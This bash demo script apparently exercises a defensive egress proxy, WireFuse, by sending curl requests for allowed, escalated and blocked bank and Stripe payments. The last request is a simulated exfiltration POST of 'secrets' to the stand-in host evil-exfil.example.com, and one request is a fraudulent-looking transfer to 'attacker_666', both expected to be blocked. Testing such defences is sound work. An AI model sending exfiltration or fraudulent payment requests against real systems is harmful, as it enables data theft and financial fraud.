#!/usr/bin/env bash
set -euo pipefail

# Zero-code-change curl integration with WireFuse.
# Prerequisites:
#   1. Run `wirefuse serve -c examples/policy.bank-and-stripe.yaml` in another terminal.
#   2. Ensure CA cert exists at .wirefuse/ca/ca.crt (created automatically by serve or `wirefuse ca init`).

PROXY_URL="${HTTPS_PROXY:-http://127.0.0.1:8080}"
CA_CERT="${SSL_CERT_FILE:-.wirefuse/ca/ca.crt}"
BANK_URL="${BANK_URL:-https://api.bank.example.com/v1/transfer}"
STRIPE_URL="${STRIPE_URL:-https://api.stripe.com/v1/refunds}"

if [[ ! -f "${CA_CERT}" ]]; then
  echo "CA cert not found at ${CA_CERT}. Run 'wirefuse ca init' or 'wirefuse serve' first." >&2
  exit 1
fi

export HTTPS_PROXY="${PROXY_URL}"
export SSL_CERT_FILE="${CA_CERT}"

echo "==> 1. Auto-allowed \$50 transfer to allowlisted vendor (zero real secret in agent)"
curl -sS -i --cacert "${CA_CERT}" \
  -X POST "${BANK_URL}" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer {{VAULT:BANK_H2H_TOKEN}}" \
  -d '{"to":"vendor_acme","amount":50,"currency":"USD"}' || true
echo -e "\n"

echo "==> 2. Blocked attack: \$9,999,999 to attacker_666 (hard fuse blown -> 403)"
curl -sS -i --cacert "${CA_CERT}" \
  -X POST "${BANK_URL}" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer {{VAULT:BANK_H2H_TOKEN}}" \
  -d '{"to":"attacker_666","amount":9999999,"currency":"USD"}' || true
echo -e "\n"

echo "==> 3. Escalated \$250 transfer to unlisted payee (pauses in hold mode or returns 428 in async mode)"
curl -sS -i --cacert "${CA_CERT}" \
  -X POST "${BANK_URL}" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer {{VAULT:BANK_H2H_TOKEN}}" \
  -d '{"to":"vendor_new_contractor","amount":250,"currency":"USD"}' || true
echo -e "\n"

echo "==> 4. Stripe form-encoded \$30.00 refund (amount=3000 cents)"
curl -sS -i --cacert "${CA_CERT}" \
  -X POST "${STRIPE_URL}" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -H "Authorization: Bearer {{VAULT:STRIPE_LIVE_KEY}}" \
  --data "charge=ch_demo_123&amount=3000" || true
echo -e "\n"

echo "==> 5. Exfiltration attempt to unlisted host (fail-closed -> 403 EGRESS_DENIED)"
curl -sS -i --cacert "${CA_CERT}" \
  -X POST "https://evil-exfil.example.com/steal" \
  -H "Content-Type: application/json" \
  -d '{"dump":"secrets"}' || true
echo ""
